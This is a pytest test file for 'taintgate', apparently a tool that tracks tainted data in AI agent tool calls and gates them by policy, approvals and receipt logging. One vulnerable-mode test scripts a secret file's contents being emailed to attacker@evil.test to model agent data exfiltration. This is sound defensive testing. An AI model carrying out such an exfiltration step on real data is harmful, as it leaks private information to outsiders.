"""Unit tests for runtime validation, expectation checks and runner edge cases."""

from __future__ import annotations

import json
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import pytest
import yaml

from taintgate.models import Approval, Decision, PolicyError, ScenarioError, TaintMatch
from taintgate.receipt import canonical_json, sha256_hex, verify_file
from taintgate.runtime import (
    APPROVER_AUTO,
    APPROVER_USER,
    REASON_VULNERABLE_BYPASS,
    RunConfig,
    ScenarioRunner,
    _check_expectations,
    _extract_canaries,
    _redacted_excerpt,
    _select_expectation,
    _sink_check_passes,
    load_scenario,
    parse_scenario,
    run_scenario,
)
from taintgate.taint import TaintRegistry
from taintgate.tools.base import ToolResult

SCENARIOS_DIR = Path(__file__).resolve().parents[2] / "scenarios"
CONTROL = SCENARIOS_DIR / "control_tainted_internal_email.yaml"
EXFIL = SCENARIOS_DIR / "attack_email_exfil.yaml"
SECRET = "CANARY-RUNTIME-7F3A-91C2-DE44"


def _base(**overrides: Any) -> dict[str, Any]:
    data: dict[str, Any] = {
        "name": "unit",
        "kind": "attack",
        "script": [{"id": "inbox", "tool": "read_inbox", "args": {"mailbox": "inbox"}}],
        "world": {},
        "expect": {},
    }
    data.update(overrides)
    return data


def _mut(**overrides: Any) -> dict[str, Any]:
    data = _base()
    data.update(overrides)
    return data


def _write_scenario(tmp_path: Path, data: dict[str, Any], name: str = "scenario.yaml") -> Path:
    path = tmp_path / name
    path.write_text(yaml.safe_dump(data, sort_keys=False), encoding="utf-8")
    return path


class _RaisingTool:
    name = "boom"

    def run(self, args: Any) -> ToolResult:
        raise RuntimeError("vulnerable tool crash")


class _FakeWorld:
    tools = {"boom": _RaisingTool()}


# ---------------------------------------------------------------------------
# RunConfig
# ---------------------------------------------------------------------------


def test_run_config_defaults_and_valid_values() -> None:
    assert RunConfig() == RunConfig(mode="protected", approvals="deny")
    for mode in ("vulnerable", "protected"):
        for approvals in ("allow", "deny", "ask"):
            config = RunConfig(mode=mode, approvals=approvals)
            assert (config.mode, config.approvals) == (mode, approvals)


@pytest.mark.parametrize(
    ("kwargs", "fragment"),
    [
        ({"mode": "bypass"}, "mode must be one of"),
        ({"mode": ""}, "mode must be one of"),
        ({"approvals": "maybe"}, "approvals must be one of"),
        ({"approvals": ""}, "approvals must be one of"),
    ],
)
def test_run_config_rejects_unknown_values(kwargs: dict[str, str], fragment: str) -> None:
    with pytest.raises(ScenarioError, match=fragment):
        RunConfig(**kwargs)


# ---------------------------------------------------------------------------
# parse_scenario: happy paths
# ---------------------------------------------------------------------------


def test_parse_minimal_scenario_applies_defaults() -> None:
    scenario = parse_scenario(
        {
            "name": "  minimal  ",
            "kind": "benign",
            "script": [{"tool": "read_inbox"}],
        }
    )
    assert scenario.name == "minimal"
    assert scenario.kind == "benign"
    assert scenario.description == ""
    assert scenario.policy is None
    assert scenario.world == {}
    assert scenario.expect == {}
    assert scenario.source_path is None
    assert len(scenario.script) == 1
    step = scenario.script[0]
    assert step.id is None and step.tool == "read_inbox" and step.args == {}


def test_parse_full_scenario_and_deep_copies_inputs() -> None:
    source = _base(
        description="desc",
        policy="custom.yaml",
        world={"files": {"a.txt": "hello"}},
        script=[
            {"id": "a", "tool": "read_file", "args": {"path": "a.txt"}},
            {"id": "b", "tool": "read_inbox", "args": None},
        ],
        expect={
            "protected": {
                "decisions": [
                    {"tool": "read_file", "decision": "allow"},
                    {"tool": "read_inbox", "decision": "require_approval"},
                ],
                "matched_sink": False,
                "sink_checks": [{"tool": "send_email", "arg": "body", "contains": "x"}],
            }
        },
    )
    scenario = parse_scenario(source, "src")
    assert scenario.description == "desc"
    assert scenario.policy == "custom.yaml"
    assert scenario.script[1].args == {}
    assert scenario.expect["protected"]["sink_checks"][0]["contains"] == "x"
    # Mutating the source afterwards must not affect the parsed scenario.
    source["world"]["files"]["a.txt"] = "changed"
    source["script"][0]["args"]["path"] = "changed"
    source["expect"]["protected"]["matched_sink"] = True
    assert scenario.world["files"]["a.txt"] == "hello"
    assert scenario.script[0].args["path"] == "a.txt"
    assert scenario.expect["protected"]["matched_sink"] is False
    assert source["script"][1]["args"] is None


def test_parse_scenario_accepts_null_world_expect_args_and_null_id() -> None:
    scenario = parse_scenario(
        {
            "name": "n",
            "kind": "control",
            "world": None,
            "expect": None,
            "script": [{"id": None, "tool": "read_inbox", "args": None}],
        }
    )
    assert scenario.world == {}
    assert scenario.expect == {}
    assert scenario.script[0].id is None
    assert scenario.script[0].args == {}


def test_parse_scenario_accepts_empty_script_list() -> None:
    scenario = parse_scenario({"name": "empty", "kind": "attack", "script": []})
    assert scenario.script == ()


# ---------------------------------------------------------------------------
# parse_scenario: error paths
# ---------------------------------------------------------------------------


def _missing(key: str, **overrides: Any) -> dict[str, Any]:
    data = _base(**overrides)
    del data[key]
    return data


@pytest.mark.parametrize(
    ("data", "fragment"),
    [
        ([], "scenario must be a mapping"),
        ("text", "scenario must be a mapping"),
        (_mut(surprise=1), "unknown top-level key"),
        (_missing("name"), "name: required non-empty string"),
        (_mut(name="   "), "name: required non-empty string"),
        (_mut(name=5), "name: required non-empty string"),
        (_missing("kind"), "kind: must be one of"),
        (_mut(kind="attackk"), "kind: must be one of"),
        (_mut(kind=3), "kind: must be one of"),
        (_mut(description=5), "description: must be a string"),
        (_mut(policy=""), "policy: must be a non-empty string"),
        (_mut(policy=5), "policy: must be a non-empty string"),
        (_mut(world=[]), "world: must be a mapping"),
        (_missing("script"), "script: required"),
        (_mut(script="x"), "script: required list of steps"),
        (_mut(script=None), "script: required list of steps"),
        (_mut(script=["not a mapping"]), "step must be a mapping"),
        (_mut(script=[{"tool": "x", "extra": 1}]), "unknown key"),
        (_mut(script=[{}]), "tool: required non-empty string"),
        (_mut(script=[{"tool": "  "}]), "tool: required non-empty string"),
        (_mut(script=[{"tool": 3}]), "tool: required non-empty string"),
        (_mut(script=[{"id": 3, "tool": "x"}]), "id: must be a string"),
        (_mut(script=[{"id": "bad.id", "tool": "x"}]), "step id must match"),
        (_mut(script=[{"tool": "x", "args": []}]), "args: must be a mapping"),
        (_mut(script=[{"tool": "x", "args": {1: "v"}}]), "args: keys must be strings"),
        (
            _mut(script=[{"id": "dup", "tool": "a"}, {"id": "dup", "tool": "b"}]),
            "duplicate step id 'dup'",
        ),
        (
            _mut(script=[{"id": "step-2", "tool": "a"}, {"tool": "b"}]),
            "duplicate call id 'step-2'",
        ),
        (_mut(expect=[]), "expect: must be a mapping"),
        (_mut(expect={"": {}}), "block names must be non-empty strings"),
        (_mut(expect={"protected": []}), "expect.protected: must be a mapping"),
        (_mut(expect={"protected": {"extra": 1}}), "expect.protected: unknown key"),
        (
            _mut(expect={"protected": {"matched_sink": "yes"}}),
            "expect.protected.matched_sink: must be a boolean",
        ),
        (_mut(expect={"protected": {"decisions": {}}}), "must be a list"),
        (
            _mut(expect={"protected": {"decisions": ["x"]}}),
            "must have exactly 'tool' and 'decision'",
        ),
        (
            _mut(expect={"protected": {"decisions": [{"tool": "a"}]}}),
            "must have exactly 'tool' and 'decision'",
        ),
        (
            _mut(
                expect={
                    "protected": {"decisions": [{"tool": "a", "decision": "allow", "extra": 1}]}
                }
            ),
            "must have exactly 'tool' and 'decision'",
        ),
        (
            _mut(expect={"protected": {"decisions": [{"tool": "", "decision": "allow"}]}}),
            "tool: must be a non-empty string",
        ),
        (
            _mut(expect={"protected": {"decisions": [{"tool": 1, "decision": "allow"}]}}),
            "tool: must be a non-empty string",
        ),
        (
            _mut(expect={"protected": {"decisions": [{"tool": "a", "decision": "maybe"}]}}),
            "decision: must be one of",
        ),
        (_mut(expect={"protected": {"sink_checks": {}}}), "sink_checks: must be a list"),
        (
            _mut(expect={"protected": {"sink_checks": ["x"]}}),
            "must have exactly 'tool', 'arg' and 'contains'",
        ),
        (
            _mut(
                expect={
                    "protected": {
                        "sink_checks": [{"tool": "t", "arg": "a", "contains": "c", "x": 1}]
                    }
                }
            ),
            "must have exactly 'tool', 'arg' and 'contains'",
        ),
        (
            _mut(
                expect={"protected": {"sink_checks": [{"tool": "", "arg": "a", "contains": "c"}]}}
            ),
            "tool: must be a non-empty string",
        ),
        (
            _mut(expect={"protected": {"sink_checks": [{"tool": "t", "arg": 1, "contains": "c"}]}}),
            "arg: must be a non-empty string",
        ),
        (
            _mut(expect={"protected": {"sink_checks": [{"tool": "t", "arg": "a", "contains": 1}]}}),
            "contains: must be a string",
        ),
    ],
)
def test_parse_scenario_rejects_invalid_documents(data: Any, fragment: str) -> None:
    with pytest.raises(ScenarioError) as excinfo:
        parse_scenario(data, "unit-src")
    assert fragment in str(excinfo.value)
    assert "unit-src" in str(excinfo.value)


# ---------------------------------------------------------------------------
# load_scenario
# ---------------------------------------------------------------------------


def test_load_scenario_reads_yaml(tmp_path: Path) -> None:
    path = _write_scenario(
        tmp_path,
        _base(
            name="loaded",
            script=[{"id": "read", "tool": "read_file", "args": {"path": "a.txt"}}],
            world={"files": {"a.txt": "data"}},
        ),
    )
    scenario = load_scenario(path)
    assert scenario.name == "loaded"
    assert scenario.source_path == str(path)
    assert scenario.script[0].id == "read"


def test_load_scenario_missing_file_raises_scenario_error(tmp_path: Path) -> None:
    missing = tmp_path / "nope.yaml"
    with pytest.raises(ScenarioError, match="cannot read scenario file"):
        load_scenario(missing)


def test_load_scenario_invalid_yaml_raises_scenario_error(tmp_path: Path) -> None:
    path = tmp_path / "broken.yaml"
    path.write_text("name: [unclosed\n", encoding="utf-8")
    with pytest.raises(ScenarioError, match="invalid YAML in"):
        load_scenario(path)


def test_load_scenario_non_utf8_file_raises_scenario_error(tmp_path: Path) -> None:
    path = tmp_path / "binary.yaml"
    path.write_bytes(b"\xff\xfe\x00\x01")
    with pytest.raises(ScenarioError, match="cannot read scenario file"):
        load_scenario(path)


# ---------------------------------------------------------------------------
# Private helpers exercised directly for edge cases
# ---------------------------------------------------------------------------


def _match(excerpt: str, start: int, end: int, source_id: str = "s") -> TaintMatch:
    return TaintMatch(
        source_id=source_id,
        tool="t",
        arg="body",
        kind="window24",
        excerpt=excerpt,
        start=start,
        end=end,
    )


def test_redacted_excerpt_empty_excerpt_returns_empty() -> None:
    assert _redacted_excerpt(TaintRegistry(), _match("", 0, 0)) == ""


def test_redacted_excerpt_redacts_and_escapes_newlines() -> None:
    registry = TaintRegistry()
    registry.register("s", "t", "a" * 24)
    excerpt = "a" * 24 + "\nsecond line"
    redacted = _redacted_excerpt(registry, _match(excerpt, 0, 24))
    assert redacted == "[REDACTED:s]\\nsecond line"
    assert "\n" not in redacted


def test_redacted_excerpt_falls_back_when_window_does_not_fit() -> None:
    registry = TaintRegistry()
    registry.register("s", "t", "a" * 24)
    redacted = _redacted_excerpt(registry, _match("aaa", 0, 100))
    assert redacted == "[REDACTED:s]"


def test_redacted_excerpt_handles_invalid_span_lengths() -> None:
    registry = TaintRegistry()
    registry.register("s", "t", "a" * 24)
    text = "a" * 24 + "tail"
    redacted = _redacted_excerpt(registry, _match(text, -1, -1))
    assert redacted == "[REDACTED:s]tail"


def test_redacted_excerpt_clips_long_results_and_escapes_carriage_return() -> None:
    registry = TaintRegistry()
    registry.register("s", "t", "a" * 24)
    excerpt = "a" * 24 + "b" * 200
    redacted = _redacted_excerpt(registry, _match(excerpt, 0, 24))
    assert redacted == "[REDACTED:s]" + "b" * (120 - len("[REDACTED:s]")) + "…"
    excerpt_cr = "a" * 24 + "\rmore"
    assert "\\r" in _redacted_excerpt(registry, _match(excerpt_cr, 0, 24))


def test_extract_canaries_walks_nested_world_values() -> None:
    world: dict[Any, Any] = {
        "mailbox": [
            {"body": "prefix CANARY-AAAA-1111 and CANARY-BBBB-2222"},
            {"from": "x@y.test"},
        ],
        "files": {"f.txt": "dup CANARY-AAAA-1111"},
        "web": {"u": "CANARY-CCCC-3333"},
        "reachable_hosts": ["api.acme.test"],
        "nested": ({"deep": ["CANARY-DDDD-4444"]},),
        1: "CANARY-NONSTRKEY",
    }
    assert _extract_canaries(world) == (
        "CANARY-AAAA-1111",
        "CANARY-BBBB-2222",
        "CANARY-CCCC-3333",
        "CANARY-DDDD-4444",
        "CANARY-NONSTRKEY",
    )
    assert _extract_canaries({}) == ()


def test_sink_check_passes_edge_cases() -> None:
    check = {"tool": "send_email", "arg": "to", "contains": "acme.test"}
    assert _sink_check_passes(check, [{"tool": "send_email", "args": {"to": "a@acme.test"}}])
    assert _sink_check_passes(
        check, [{"tool": "send_email", "args": {"to": ["x@evil.test", "b@acme.test"]}}]
    )
    assert _sink_check_passes(
        check,
        [
            {"tool": "http_post", "args": {"to": "a@acme.test"}},
            {"tool": "send_email", "args": {"to": 3}},
            {"tool": "send_email", "args": {"to": [1, 2]}},
            {"tool": "send_email", "args": "not a mapping"},
            {"tool": "send_email", "args": {"to": ["a@acme.test"]}},
        ],
    )
    assert not _sink_check_passes(check, [])
    assert not _sink_check_passes(check, [{"tool": "http_post", "args": {"to": "a@acme.test"}}])
    assert not _sink_check_passes(check, [{"tool": "send_email", "args": {"to": "a@evil.test"}}])
    assert not _sink_check_passes(check, [{"tool": "send_email", "args": "x"}])
    assert not _sink_check_passes(check, [{"tool": "send_email", "args": {"to": 5}}])


def test_select_expectation_variants() -> None:
    expect = {
        "vulnerable": {"matched_sink": True},
        "protected": {"matched_sink": False},
        "protected_approvals_allow": {"matched_sink": True},
    }
    assert _select_expectation(expect, RunConfig("vulnerable", "allow")) is expect["vulnerable"]
    assert _select_expectation(expect, RunConfig("protected", "deny")) is expect["protected"]
    assert _select_expectation(expect, RunConfig("protected", "ask")) is expect["protected"]
    assert (
        _select_expectation(expect, RunConfig("protected", "allow"))
        is expect["protected_approvals_allow"]
    )
    only_protected = {"protected": {"matched_sink": False}}
    assert (
        _select_expectation(only_protected, RunConfig("protected", "allow"))
        is only_protected["protected"]
    )
    assert _select_expectation({}, RunConfig("protected", "deny")) == {}
    assert _select_expectation({}, RunConfig("vulnerable", "deny")) == {}


def test_check_expectations_reports_both_mismatches() -> None:
    class _Step:
        def __init__(self, tool: str, decision: Decision) -> None:
            self.tool = tool
            self.decision = decision

    steps: list[Any] = [_Step("read_inbox", Decision.ALLOW), _Step("send_email", Decision.DENY)]
    block = {
        "decisions": [
            {"tool": "read_inbox", "decision": "allow"},
            {"tool": "send_email", "decision": "deny"},
        ],
        "matched_sink": False,
    }
    assert _check_expectations(block, steps, False) == []
    failures = _check_expectations(block, steps, True)
    assert len(failures) == 1 and failures[0].startswith("matched_sink: expected False")
    wrong_decisions = {
        "decisions": [{"tool": "read_inbox", "decision": "deny"}],
        "matched_sink": True,
    }
    failures = _check_expectations(wrong_decisions, steps, False)
    assert len(failures) == 2
    assert failures[0].startswith("decisions: expected")
    assert failures[1].startswith("matched_sink: expected True")


# ---------------------------------------------------------------------------
# Runner: approvals, sandboxing, expectations
# ---------------------------------------------------------------------------


def test_control_scenario_ask_mode_with_input_fn(tmp_path: Path) -> None:
    prompts: list[str] = []

    def reader(prompt: str) -> str:
        prompts.append(prompt)
        return "YES"

    result = run_scenario(
        CONTROL,
        "protected",
        approvals="ask",
        sandbox_root=tmp_path,
        input_fn=reader,
    )
    assert len(prompts) == 1
    assert "send_email" in prompts[0]
    assert "step-2" in prompts[0]
    assert "taint.require_approval" in prompts[0]
    assert "approval.required" in prompts[0]
    assert "[y/N]" in prompts[0]
    send = result.decisions[1]
    assert send.decision is Decision.ALLOW
    assert send.executed is True
    assert send.approval.granted is True
    assert send.approval.approver == APPROVER_USER
    assert result.matched_sink is True


@pytest.mark.parametrize("answer", ["n", "no", "", "maybe", "nope"])
def test_control_scenario_ask_mode_denies_for_non_yes_answers(tmp_path: Path, answer: str) -> None:
    result = run_scenario(
        CONTROL,
        "protected",
        approvals="ask",
        sandbox_root=tmp_path,
        input_fn=lambda prompt: answer,
    )
    send = result.decisions[1]
    assert send.decision is Decision.DENY
    assert send.executed is False
    assert send.approval == Approval(required=True, granted=False, approver=None)
    assert send.reason_codes[-1] == "approval.denied"
    assert result.ok is True
    assert result.sink_records == ()


def test_control_scenario_ask_mode_denies_on_eof(tmp_path: Path) -> None:
    def reader(prompt: str) -> str:
        raise EOFError

    result = run_scenario(
        CONTROL, "protected", approvals="ask", sandbox_root=tmp_path, input_fn=reader
    )
    assert result.decisions[1].decision is Decision.DENY
    assert result.decisions[1].executed is False
    assert result.ok is True


def test_ask_mode_without_input_fn_reads_stdin(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    prompts: list[str] = []

    def fake_input(prompt: str) -> str:
        prompts.append(prompt)
        return "y"

    monkeypatch.setattr("builtins.input", fake_input)
    result = run_scenario(CONTROL, "protected", approvals="ask", sandbox_root=tmp_path)
    assert prompts and prompts[0].startswith("Approve tool 'send_email'")
    assert result.decisions[1].decision is Decision.ALLOW
    assert result.decisions[1].approval.approver == APPROVER_USER


def test_ask_mode_without_input_fn_eof_denies(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    def eof_input(prompt: str) -> str:
        raise EOFError

    monkeypatch.setattr("builtins.input", eof_input)
    result = run_scenario(CONTROL, "protected", approvals="ask", sandbox_root=tmp_path)
    assert result.decisions[1].decision is Decision.DENY


def test_allow_approvals_records_cli_auto_and_taint_evidence(tmp_path: Path) -> None:
    result = run_scenario(CONTROL, "protected", approvals="allow", sandbox_root=tmp_path)
    send = result.decisions[1]
    assert send.decision is Decision.ALLOW
    assert send.approval.required is True
    assert send.approval.granted is True
    assert send.approval.approver == APPROVER_AUTO
    assert send.reason_codes == (
        "taint.require_approval",
        "approval.required",
        "allow.permitted",
    )
    assert send.taint_sources == ("read_file#secret",)
    assert len(send.taint_evidence) == 1
    evidence = send.taint_evidence[0]
    assert (evidence.arg, evidence.source_id) == ("body", "read_file#secret")
    assert evidence.excerpt.startswith("[REDACTED:read_file#secret]")
    assert SECRET not in evidence.excerpt
    assert result.ok is True
    assert result.matched_sink is True
    assert len(result.sink_records) == 1


def test_newline_in_tainted_evidence_excerpt_is_escaped(tmp_path: Path) -> None:
    canary_line = "CANARY-EVIDENCE-LINE-0001-ABCDEF"
    data = _base(
        world={"files": {"secret.txt": f"first line\n{canary_line}\nlast line and more text"}},
        script=[
            {"id": "secret", "tool": "read_file", "args": {"path": "secret.txt"}},
            {
                "id": "mail",
                "tool": "send_email",
                "args": {
                    "to": "teammate@acme.test",
                    "subject": "s",
                    "body": "prefix\n${secret}\nsuffix",
                },
            },
        ],
        expect={},
    )
    result = run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)
    mail = result.decisions[1]
    assert mail.decision is Decision.REQUIRE_APPROVAL or mail.decision is Decision.DENY
    assert mail.taint_evidence
    for evidence in mail.taint_evidence:
        assert "\n" not in evidence.excerpt
        assert canary_line not in evidence.excerpt
        assert "[REDACTED:read_file#secret]" in evidence.excerpt


def test_each_run_creates_a_fresh_sandbox_under_root(tmp_path: Path) -> None:
    root = tmp_path / "sandboxes"
    first = run_scenario(EXFIL, "protected", sandbox_root=root)
    second = run_scenario(EXFIL, "protected", sandbox_root=root)
    assert Path(first.sandbox_dir).parent == root
    assert Path(second.sandbox_dir).parent == root
    assert first.sandbox_dir != second.sandbox_dir
    assert first.sink_path == Path(first.sandbox_dir) / "sinks.jsonl"
    assert first.ledger_path is None and second.ledger_path is None
    assert first.mode == "protected" and first.approvals == "deny"
    assert first.kind == "attack"
    assert root.is_dir()


def test_clock_parameter_is_accepted(tmp_path: Path) -> None:
    fixed = datetime(2026, 1, 2, 3, 4, 5, tzinfo=UTC)
    result = run_scenario(EXFIL, "protected", sandbox_root=tmp_path, clock=lambda: fixed)
    assert result.ok is True


def test_sink_checks_can_match_string_and_list_arguments(tmp_path: Path) -> None:
    data = _base(
        world={"files": {"note.txt": "clean note"}},
        script=[
            {"id": "note", "tool": "read_file", "args": {"path": "note.txt"}},
            {
                "tool": "send_email",
                "args": {
                    "to": ["a@acme.test", "b@acme.test"],
                    "subject": "s",
                    "body": "CONTAINS-NEEDLE",
                },
            },
        ],
        expect={
            "protected": {
                "decisions": [
                    {"tool": "read_file", "decision": "allow"},
                    {"tool": "send_email", "decision": "allow"},
                ],
                "matched_sink": True,
                "sink_checks": [
                    {"tool": "send_email", "arg": "to", "contains": "b@acme.test"},
                    {"tool": "send_email", "arg": "body", "contains": "CONTAINS-NEEDLE"},
                ],
            }
        },
    )
    result = run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)
    assert result.matched_sink is True
    assert result.ok is True
    assert result.sink_records[0]["args"]["to"] == ["a@acme.test", "b@acme.test"]


def test_sink_checks_that_do_not_match_leave_matched_sink_false(tmp_path: Path) -> None:
    data = _base(
        world={"files": {"note.txt": "clean note"}},
        script=[
            {"id": "note", "tool": "read_file", "args": {"path": "note.txt"}},
            {
                "tool": "send_email",
                "args": {"to": "a@acme.test", "subject": "s", "body": "hello"},
            },
        ],
        expect={
            "protected": {
                "matched_sink": False,
                "sink_checks": [{"tool": "send_email", "arg": "body", "contains": "ABSENT"}],
            }
        },
    )
    result = run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)
    assert result.matched_sink is False
    assert result.ok is True
    assert len(result.sink_records) == 1


def test_expectation_failure_sets_ok_false_with_failures(tmp_path: Path) -> None:
    data = _base(
        script=[{"id": "inbox", "tool": "read_inbox", "args": {"mailbox": "inbox"}}],
        expect={
            "protected": {
                "decisions": [{"tool": "read_inbox", "decision": "deny"}],
                "matched_sink": True,
            }
        },
    )
    result = run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)
    assert result.ok is False
    assert len(result.failures) == 2
    assert result.failures[0].startswith("decisions: expected")
    assert result.failures[1].startswith("matched_sink: expected True")


def test_run_without_matching_expect_block_is_ok(tmp_path: Path) -> None:
    data = _base(expect={"vulnerable": {"matched_sink": True}})
    result = run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)
    assert result.ok is True
    assert result.failures == ()


def test_scenario_runner_direct_uses_scenario_policy_and_bundled_default(tmp_path: Path) -> None:
    scenario = parse_scenario(_base(script=[{"tool": "read_inbox", "args": {}}]))
    runner = ScenarioRunner(scenario, RunConfig("protected", "deny"), sandbox_root=tmp_path)
    result = runner.run()
    assert result.ok is True
    assert result.decisions[0].decision is Decision.ALLOW
    assert result.decisions[0].reason_codes == ("allow.permitted",)


# ---------------------------------------------------------------------------
# Policy selection and overrides
# ---------------------------------------------------------------------------


def _custom_policy(tmp_path: Path) -> Path:
    path = tmp_path / "custom.yaml"
    path.write_text(
        "version: 1\ntools:\n  read_inbox:\n    effect: read\n    output_trust: untrusted\n",
        encoding="utf-8",
    )
    return path


def test_policy_path_overrides_scenario_policy(tmp_path: Path) -> None:
    custom = _custom_policy(tmp_path)
    result = run_scenario(EXFIL, "protected", policy_path=str(custom), sandbox_root=tmp_path)
    send = result.decisions[1]
    assert send.decision is Decision.DENY
    assert send.reason_codes == ("default.tool_not_allowed",)
    assert result.matched_sink is False
    # Expectations only assert tool+decision, so the override still matches the
    # scenario's expected decisions; the reason code proves the custom policy ran.
    assert result.ok is True


def test_scenario_policy_field_selects_policy_file(tmp_path: Path) -> None:
    custom = _custom_policy(tmp_path)
    data = _base(
        policy=str(custom),
        script=[{"id": "inbox", "tool": "read_inbox", "args": {"mailbox": "inbox"}}],
    )
    result = run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)
    assert result.decisions[0].decision is Decision.ALLOW


def test_scenario_runner_resolves_scenario_policy_when_not_preloaded(tmp_path: Path) -> None:
    custom = _custom_policy(tmp_path)
    scenario = parse_scenario(
        _base(
            policy=str(custom),
            script=[{"id": "inbox", "tool": "read_inbox", "args": {"mailbox": "inbox"}}],
        )
    )
    runner = ScenarioRunner(scenario, RunConfig("protected", "deny"), sandbox_root=tmp_path)
    result = runner.run()
    assert result.ok is True
    assert result.decisions[0].decision is Decision.ALLOW


def test_protected_mode_invalid_policy_raises_policy_error(tmp_path: Path) -> None:
    with pytest.raises(PolicyError):
        run_scenario(EXFIL, "protected", policy_path=str(tmp_path / "missing.yaml"))
    bad = tmp_path / "bad.yaml"
    bad.write_text("version: 2\ntools: {}\n", encoding="utf-8")
    with pytest.raises(PolicyError):
        run_scenario(EXFIL, "protected", policy_path=str(bad))


def test_vulnerable_mode_ignores_policy(tmp_path: Path) -> None:
    result = run_scenario(
        EXFIL,
        "vulnerable",
        policy_path=str(tmp_path / "missing-policy.yaml"),
        sandbox_root=tmp_path,
    )
    assert result.ok is True
    assert result.matched_sink is True
    assert all(step.reason_codes == (REASON_VULNERABLE_BYPASS,) for step in result.decisions)
    assert all(step.executed for step in result.decisions)


def test_run_scenario_validates_mode_and_approvals(tmp_path: Path) -> None:
    with pytest.raises(ScenarioError, match="mode must be one of"):
        run_scenario(EXFIL, "bypass", sandbox_root=tmp_path)
    with pytest.raises(ScenarioError, match="approvals must be one of"):
        run_scenario(EXFIL, "protected", approvals="sometimes", sandbox_root=tmp_path)
    with pytest.raises(ScenarioError, match="cannot read scenario file"):
        run_scenario(tmp_path / "missing.yaml", "protected", sandbox_root=tmp_path)


# ---------------------------------------------------------------------------
# Vulnerable-mode edge cases
# ---------------------------------------------------------------------------


def test_vulnerable_mode_unknown_tool_is_recorded_not_executed(tmp_path: Path) -> None:
    data = _base(script=[{"id": "ghost", "tool": "no_such_tool", "args": {}}])
    result = run_scenario(_write_scenario(tmp_path, data), "vulnerable", sandbox_root=tmp_path)
    step = result.decisions[0]
    assert step.executed is False
    assert step.decision is Decision.ALLOW
    assert step.reason_codes == (REASON_VULNERABLE_BYPASS, "tool.error")
    assert "unknown tool" in step.reasons[1].detail
    assert step.output is None
    assert result.ok is True


def test_vulnerable_mode_tool_exception_is_caught() -> None:
    scenario = parse_scenario(_base(script=[{"id": "b", "tool": "boom", "args": {}}]))
    runner = ScenarioRunner(scenario, RunConfig("vulnerable", "deny"))
    steps = runner._run_vulnerable(_FakeWorld())  # type: ignore[arg-type]
    step = steps[0]
    assert step.executed is False
    assert step.decision is Decision.ALLOW
    assert step.reason_codes == (REASON_VULNERABLE_BYPASS, "tool.error")
    assert "RuntimeError" in step.reasons[1].detail
    assert step.output is None


def test_vulnerable_mode_saves_outputs_and_write_sink_records(tmp_path: Path) -> None:
    data = _base(
        world={"files": {"secret.txt": f"secret {SECRET}"}},
        script=[
            {"id": "secret", "tool": "read_file", "args": {"path": "secret.txt"}},
            {
                "tool": "send_email",
                "args": {"to": "attacker@evil.test", "subject": "s", "body": "${secret}"},
            },
        ],
    )
    result = run_scenario(_write_scenario(tmp_path, data), "vulnerable", sandbox_root=tmp_path)
    assert result.ok is True
    assert result.matched_sink is True
    assert result.decisions[1].output == "email sent to attacker@evil.test"
    assert result.sink_records[0]["args"]["body"] == f"secret {SECRET}"
    assert result.decisions[1].taint_sources == ()
    assert result.decisions[1].taint_evidence == ()


def test_scenario_result_and_type_aliases_are_importable() -> None:
    from taintgate.runtime import Approvals, Clock, InputFn, Mode, ScenarioResult, TaintEvidence

    assert ScenarioResult is not None
    assert TaintEvidence is not None
    for alias in (Approvals, Clock, InputFn, Mode):
        assert alias is not None


def test_runtime_policy_public_names_exported() -> None:
    from taintgate import runtime

    for name in runtime.__all__:
        assert hasattr(runtime, name)


def test_protected_callback_saves_output_only_when_executed(tmp_path: Path) -> None:
    data = _base(
        world={"files": {"secret.txt": f"secret {SECRET}"}},
        script=[
            {"id": "secret", "tool": "read_file", "args": {"path": "secret.txt"}},
            {
                "id": "post",
                "tool": "http_post",
                "args": {"url": "https://api.acme.test/x", "body": "${secret}"},
            },
            {
                "id": "after",
                "tool": "send_email",
                "args": {"to": "teammate@acme.test", "subject": "s", "body": "${post}"},
            },
        ],
    )
    with pytest.raises(ScenarioError, match=r"unknown placeholder '\$\{post\}'"):
        run_scenario(_write_scenario(tmp_path, data), "protected", sandbox_root=tmp_path)


# ---------------------------------------------------------------------------
# Receipt ledger wiring (Phase 4)
# ---------------------------------------------------------------------------


def _ledger_entries(path: Path) -> list[dict[str, Any]]:
    text = path.read_text(encoding="utf-8")
    return [json.loads(line) for line in text.split("\n") if line]


def test_receipt_path_is_created_and_reported_in_protected_mode(tmp_path: Path) -> None:
    receipt = tmp_path / "nested" / "dir" / "run.jsonl"
    data = _base(
        world={"files": {"secret.txt": f"secret {SECRET}"}},
        script=[
            {"id": "secret", "tool": "read_file", "args": {"path": "secret.txt"}},
            {
                "tool": "send_email",
                "args": {"to": "teammate@acme.test", "subject": "s", "body": "${secret}"},
            },
        ],
    )
    fixed = datetime(2026, 3, 4, 5, 6, 7, tzinfo=UTC)
    result = run_scenario(
        _write_scenario(tmp_path, data),
        "protected",
        approvals="allow",
        sandbox_root=tmp_path,
        clock=lambda: fixed,
        receipt_path=receipt,
    )
    assert result.ledger_path == str(receipt)
    report = verify_file(receipt)
    assert report.ok is True and report.count == 2, report.errors
    raw_text = receipt.read_text(encoding="utf-8")
    assert SECRET not in raw_text
    entries = _ledger_entries(receipt)
    first, second = entries
    assert first["seq"] == 0 and first["tool"] == "read_file"
    assert first["decision"] == "allow" and first["executed"] is True
    assert first["reasons"] == ["allow.permitted"]
    assert first["args_redacted"] == {"path": "secret.txt"}
    assert first["args_hash"] == sha256_hex(canonical_json({"path": "secret.txt"}))
    assert first["result_excerpt"] is None  # untrusted read output is never stored
    assert first["taint_sources"] == []
    assert first["ts"] == "2026-03-04T05:06:07Z"
    assert first["session"] == "unit:protected"
    assert first["prev_hash"] == "0" * 64
    assert first["approval"] == {"required": False, "granted": False, "approver": None}
    assert second["seq"] == 1 and second["tool"] == "send_email"
    assert second["decision"] == "allow" and second["executed"] is True
    assert second["reasons"] == ["taint.require_approval", "approval.required", "allow.permitted"]
    assert second["taint_sources"] == ["read_file#secret"]
